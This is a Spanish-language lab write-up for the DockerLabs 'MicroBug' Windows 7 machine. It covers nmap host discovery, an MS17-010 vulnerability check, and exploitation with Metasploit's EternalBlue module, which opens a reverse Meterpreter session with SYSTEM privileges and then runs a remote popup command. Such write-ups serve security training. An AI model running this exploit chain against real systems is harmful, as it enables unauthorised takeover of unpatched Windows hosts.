# DockerLabs - Máquina MicroBug

**Plataforma:** DockerLabs \
**Dificultad:** Muy Fácil \
**Fecha:** 2026-11-30 \
**Autor:** ghostface

---

## Resumen

**MicroBug** es una máquina virtual **Windows** vulnerable a través del servicio **SMB** en el puerto **445/tcp**. El objetivo del laboratorio consiste en descubrir su dirección IP en la red local, enumerar el servicio SMB, identificar la vulnerabilidad expuesta y explotarla para obtener acceso completo al sistema.

**Conceptos trabajados:**

- Despliegue e importación de máquinas virtuales en VirtualBox (`.ova`)
- Descubrimiento de hosts y escaneo de servicios en red (Nmap)
- Enumeración y explotación del protocolo SMB (puerto 445)

## 1. Despliegue de la máquina en VirtualBox

A diferencia de los laboratorios basados en contenedores Docker, **MicroBug** se distribuye como una imagen de máquina virtual que debemos importar en **VirtualBox**:

1. **Descomprimir el archivo:** Extraemos el contenido del paquete `.zip` descargado para obtener el archivo de imagen `.ova`.
2. **Importar en VirtualBox:** Abrimos el archivo `.ova` con **VirtualBox Manager** para iniciar la importación automática de la máquina virtual.
3. **Configurar la interfaz de red:** Una vez importada, accedemos a **Configuración → Red**, habilitamos el adaptador y seleccionamos el modo **Adaptador puente** (_Bridged Adapter_) para que la máquina reciba una dirección IP dentro de nuestra misma red local.
4. **Iniciar el entorno:** Guardamos la configuración y encendemos la máquina virtual.

![Despliegue de la máquina en VirtualBox](images/01-Despliegue.png)

## 2. Reconocimiento

### Descubrimiento de hosts en la red local

Al haber configurado la máquina virtual en modo **Adaptador puente**, ejecutamos un escaneo sobre el segmento de red local (`192.168.100.0/24`) para identificar la dirección IP asignada a la máquina Windows:

```bash
nmap 192.168.100.0/24
```

- `nmap`: Herramienta de exploración de red y auditoría de seguridad.
- `192.168.100.0/24`: Rango de red local que escanea los 254 hosts disponibles en la subred para detectar equipos activos y sus puertos principales.

![Descubrimiento de la máquina en la red](images/02-Descubrimiento-red.png)

Tras revisar los hosts activos detectados en la subred, identificamos que la máquina objetivo corresponde a la dirección IP `192.168.100.254`.

### Verificación de conectividad

Comprobamos que tenemos comunicación directa con la máquina objetivo enviando cuatro paquetes ICMP:

```bash
ping -c 4 192.168.100.254
```

- `ping`: Utilidad que envía solicitudes de eco ICMP para verificar la conectividad y medir la latencia con el objetivo.
- `-c 4`: Limita el envío a exactamente 4 paquetes.

![Verificación de conectividad](images/03-Verificar-conectividad.png)

Al obtener respuesta con un valor de `TTL = 128`, confirmamos que se trata de un sistema operativo **Windows**.

### Escaneo de puertos y enumeración de servicios

Una vez confirmada la dirección IP real de la máquina virtual en VirtualBox (`192.168.100.254`, identificable por su dirección MAC `08:00:27:D9:DA:5E`), realizamos un escaneo completo sobre los 65.535 puertos TCP para identificar los servicios activos, sus versiones y la información del sistema operativo:

```bash
nmap -p- -sS -sC -sV 192.168.100.254
```

- `-p-`: Escanea la totalidad de los 65.535 puertos TCP.
- `-sS`: Ejecuta un escaneo silencioso (_SYN scan_), enviando paquetes SYN sin completar la conexión TCP.
- `-sC`: Ejecuta los scripts por defecto de Nmap (NSE) para enumerar información adicional de cada servicio.
- `-sV`: Sondea los puertos abiertos para determinar el nombre y la versión exacta del servicio expuesto.

![Escaneo de puertos y servicios](images/04-Escaneo-de-puertos.png)

#### Servicios expuestos

El escaneo confirma que la máquina objetivo (`MARIO-PC`) ejecuta **Windows 7 Ultimate 7601 Service Pack 1** y expone los siguientes puertos abiertos:

- **135/tcp (`msrpc`):** Servicio Microsoft Windows RPC.
- **139/tcp (`netbios-ssn`):** Servicio de sesión NetBIOS sobre TCP/IP.
- **445/tcp (`microsoft-ds`):** Servicio de compartición de archivos SMB (`SMBv1` / `SMBv2.1`) con firma de mensajes deshabilitada (`message_signing: disabled`).
- **5000/tcp (`tcpwrapped`):** Puerto TCP filtrado o envuelto.

## 3. Enumeración de vulnerabilidades y explotación de SMB

### Detección de vulnerabilidades en el servicio SMB

Al identificar que la máquina ejecuta **Windows 7 Ultimate SP1** y expone el puerto `445/tcp` con firma de mensajes deshabilitada, lanzamos el script de detección de vulnerabilidades SMB de Nmap para confirmar si el sistema es susceptible a **EternalBlue (`MS17-010`)**:

```bash
nmap -p 445 --script smb-vuln-ms17-010 192.168.100.254
```

- `-p 445`: Limita el escaneo exclusivamente al puerto `445/tcp` donde opera el servicio SMB (`microsoft-ds`).
- `--script smb-vuln-ms17-010`: Ejecuta el script NSE encargado de verificar de forma segura si el objetivo es vulnerable a la ejecución remota de código **MS17-010** en SMBv1.

![Detección de vulnerabilidad MS17-010 con Nmap](images/05-Deteccion-MS17-010.png)

#### Análisis del resultado del escaneo

La salida de Nmap confirma de manera concluyente que el objetivo es explotable:

- **`State: VULNERABLE`:** Confirma que el servicio SMBv1 en `192.168.100.254` no cuenta con los parches de seguridad de Microsoft.
- **`IDs: CVE:CVE-2017-0143` (`ms17-010`):** Identifica una vulnerabilidad crítica de ejecución remota de código (_Remote Code Execution_) en los servidores Microsoft SMBv1, con factor de riesgo alto (`Risk factor: HIGH`), que permite ejecutar código arbitrario con privilegios de sistema sin necesidad de autenticación previa.

### Inicio de Metasploit Framework

Una vez confirmada la vulnerabilidad (`State: VULNERABLE`), iniciamos **Metasploit Framework** con privilegios de superusuario para cargar el módulo de explotación correspondiente:

```bash
sudo msfconsole
```

- `sudo msfconsole`: Inicia la consola interactiva de **Metasploit Framework** con permisos de administrador (`root`), necesarios para gestionar los sockets y _listeners_ de conexión inversa.

![Inicio de Metasploit](images/06-Inicio-Metasploit.png)

### Selección del módulo EternalBlue (`MS17-010`)

Dentro de la consola interactiva de Metasploit, seleccionamos el exploit remoto diseñado para vulnerar el servicio SMBv1 en sistemas Windows 7 / Server 2008 R2:

```bash
use exploit/windows/smb/ms17_010_eternalblue
```

- `use exploit/windows/smb/ms17_010_eternalblue`: Carga el módulo de explotación remota para **CVE-2017-0144 (EternalBlue)**, el cual aprovecha un desbordamiento de búfer en el manejo de paquetes SMBv1 para ejecutar código arbitrario a nivel de kernel.

![Selección del exploit EternalBlue](images/07-Seleccion-EternalBlue.png)

### Configuración de parámetros del exploit

Establecemos la dirección IP de la máquina víctima (`RHOSTS`) y la dirección IP de escucha de nuestra máquina Kali (`LHOST`) para recibir la sesión inversa:

```bash
set RHOSTS 192.168.100.254
set LHOST 192.168.100.240
show options
```

- `set RHOSTS 192.168.100.254`: Define la dirección IP objetivo de la máquina **MicroBug**.
- `set LHOST 192.168.100.240`: Establece la IP local de Kali Linux donde el _handler_ esperará la conexión inversa.
- `show options`: Verifica que todos los parámetros obligatorios estén correctamente asignados antes de lanzar el ataque.

![Configuración de opciones del exploit](images/08-Opciones-EternalBlue.png)

### Ejecución del exploit y obtención de acceso remoto

Con los parámetros verificados, lanzamos el ataque contra la máquina objetivo:

```bash
run
```

- `run`: Ejecuta el exploit contra el puerto `445/tcp` de `192.168.100.254`, inyecta el _shellcode_ en memoria y abre una sesión remota de **Meterpreter** (`Meterpreter session 1 opened`) con máximos privilegios sobre el sistema.

![Explotación exitosa y sesión Meterpreter](images/09-Explotacion-exitosa.png)

## 4. Post-explotación y verificación de privilegios

### Comprobación de identidad y nivel de acceso

Una vez dentro de la sesión de **Meterpreter**, verificamos el usuario con el que se está ejecutando nuestra sesión y recopilamos la información básica del sistema comprometido:

```bash
getuid
sysinfo
```

- `getuid`: Muestra el identificador de usuario actual de la sesión remota (`Server username: NT AUTHORITY\SYSTEM`), confirmando que el exploit **EternalBlue** otorgó directamente el nivel más alto de privilegios en Windows (superior incluso a una cuenta de administrador estándar), haciendo innecesaria una fase adicional de escalada de privilegios.
- `sysinfo`: Despliega los detalles del equipo víctima, confirmando que se trata de `MARIO-PC` ejecutando `Windows 7 (6.1 Build 7601, Service Pack 1)` de arquitectura `x64` dentro del grupo de trabajo `WORKGROUP`.

![Verificación de privilegios SYSTEM e información del sistema](images/10-Verificacion-privilegios.png)

### Prueba de impacto mediante mensaje emergente en el sistema

Para demostrar el control interactivo sobre la máquina comprometida desde nuestra sesión con privilegios `NT AUTHORITY\SYSTEM`, abrimos una consola nativa de Windows y enviamos una notificación emergente a las sesiones de usuario activas:

```bash
shell
```

```cmd
msg * "acceso desde kali"
```

- `shell`: Abre una instancia interactiva del símbolo del sistema de Windows (`cmd.exe`) desde la sesión de **Meterpreter**.
- `msg * "acceso desde kali"`: Ejecuta la utilidad nativa `msg.exe` de Windows utilizando el comodín `*` para enviar el cuadro de diálogo con el texto `"acceso desde kali"` a todas las sesiones de usuario activas en la máquina.

![Ejecución del comando msg desde la shell remota](images/11-Comando-msg-kali.png)

Al ejecutar la instrucción, se despliega inmediatamente la ventana emergente en el escritorio de la máquina virtual **MicroBug**, confirmando la ejecución remota de comandos sobre la interfaz gráfica del sistema objetivo:

![Ventana emergente en Windows 7](images/12-Ventana-emergente-windows.png)
